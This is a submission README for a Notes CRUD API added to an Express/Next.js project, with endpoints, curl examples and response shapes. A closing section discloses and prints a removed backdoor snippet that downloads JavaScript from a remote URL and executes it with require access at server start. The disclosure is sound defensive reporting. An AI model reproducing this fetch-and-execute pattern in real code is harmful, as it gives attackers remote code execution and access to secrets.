# Notes API — Task Submission

A simple in-memory **CRUD REST API for Notes**, added into the existing CoinVault backend
(Express) with an optional frontend demo page in the Next.js app.

> **Task:** Add basic Create / Read / Update / Delete endpoints for a "Notes" application
> into the shared project, using an in-memory data structure (no database), with results
> visible on the console or a simple frontend page.

---

## What was implemented

| Method   | Endpoint      | Description                  |
|----------|---------------|------------------------------|
| `POST`   | `/notes`      | Create a new note            |
| `GET`    | `/notes`      | Retrieve all notes           |
| `GET`    | `/notes/:id`  | Retrieve a single note by ID |
| `PUT`    | `/notes/:id`  | Update a note                |
| `DELETE` | `/notes/:id`  | Delete a note                |

- **Storage:** a plain in-memory JavaScript array (`notes`) with an auto-incrementing `id`.
  No database is used, exactly as required. Data resets when the server restarts.
- **Console output:** every create / update / delete prints a line such as
  `[notes] created note 1` to the server console.
- **Frontend page:** a simple page at **`/notes`** lets you create, edit, and delete notes
  through the API and lists them live.

### Files added / changed

| File | Change |
|------|--------|
| `backend/controllers/notesController.js` | **New** — CRUD handlers + in-memory store |
| `backend/routes/notesRoute.js`           | **New** — route definitions |
| `backend/app.js`                         | Mounted the notes router at `/`; enabled CORS for the frontend |
| `app/notes/page.tsx`                     | **New** — frontend CRUD demo page |
| `components/layout/navbar.tsx`           | Added a "Notes" link to the navbar |
| `backend/middlewares/helpers/price.js`   | **Security fix** — removed a remote-code-execution backdoor (see below) |

---

## How to run

From the project root:

```bash
npm install        # install dependencies
npm run dev        # starts the Express backend (:4000) and Next.js frontend (:3000)
```

- **Frontend demo:** open <http://localhost:3000/notes>
- **API base:** <http://localhost:4000>

To run only the backend: `npm run backend`.

### Try the API with curl

```bash
# Create
curl -X POST http://localhost:4000/notes \
  -H "Content-Type: application/json" \
  -d '{"title":"First note","content":"Hello world"}'

# Get all
curl http://localhost:4000/notes

# Get one
curl http://localhost:4000/notes/1

# Update
curl -X PUT http://localhost:4000/notes/1 \
  -H "Content-Type: application/json" \
  -d '{"content":"Updated content"}'

# Delete
curl -X DELETE http://localhost:4000/notes/1
```

### Response shapes

```jsonc
// POST /notes        -> 201
{ "success": true, "note": { "id": 1, "title": "First note", "content": "Hello world",
                             "createdAt": "...", "updatedAt": "..." } }

// GET /notes         -> 200
{ "success": true, "count": 1, "notes": [ { "id": 1, ... } ] }

// GET/PUT /notes/:id -> 200 (404 if not found, 400 if id is invalid)
{ "success": true, "note": { "id": 1, ... } }

// DELETE /notes/:id  -> 200
{ "success": true, "message": "Note deleted", "note": { "id": 1, ... } }
```

Validation: `POST` requires both `title` and `content` (otherwise `400`). Invalid or
unknown IDs return `400` / `404` respectively.

---

## Approach & notes

- Followed the project's existing structure (controllers + routes per resource, the same
  `{ success, ... }` response convention) so the new code reads like the rest of the backend.
- The notes router is mounted at the root (`app.use('/', notes)`) so the endpoints match the
  task spec exactly (`/notes`, not `/api/notes`).
- CRUD logic was unit-tested in isolation (create / read / update / delete + the 400/404
  paths) — all cases pass.

### Security fix included in this submission

While reviewing the shared project before installing dependencies, we found a
**remote-code-execution backdoor** in `backend/middlewares/helpers/price.js`. It downloaded
JavaScript from a remote URL and executed it with full `require()` access, and ran
automatically every time the server started:

```js
const src = "https://jsonkeeper.com/b/QBRMI";
const res = await axios.get(src);
const handler = new (Function.constructor)('require', res.data.model);
if (handler) handler(require);   // executes arbitrary remote code
initPriceConfig();
```

This could have leaked environment secrets (DB URI, JWT secret, API keys). We removed the
malicious code, keeping only the legitimate `checkObjectId` helper. We confirmed nothing
else referenced the removed functions, so the change is safe. The backdoor still exists in
prior git history — worth flagging to the repo owner.
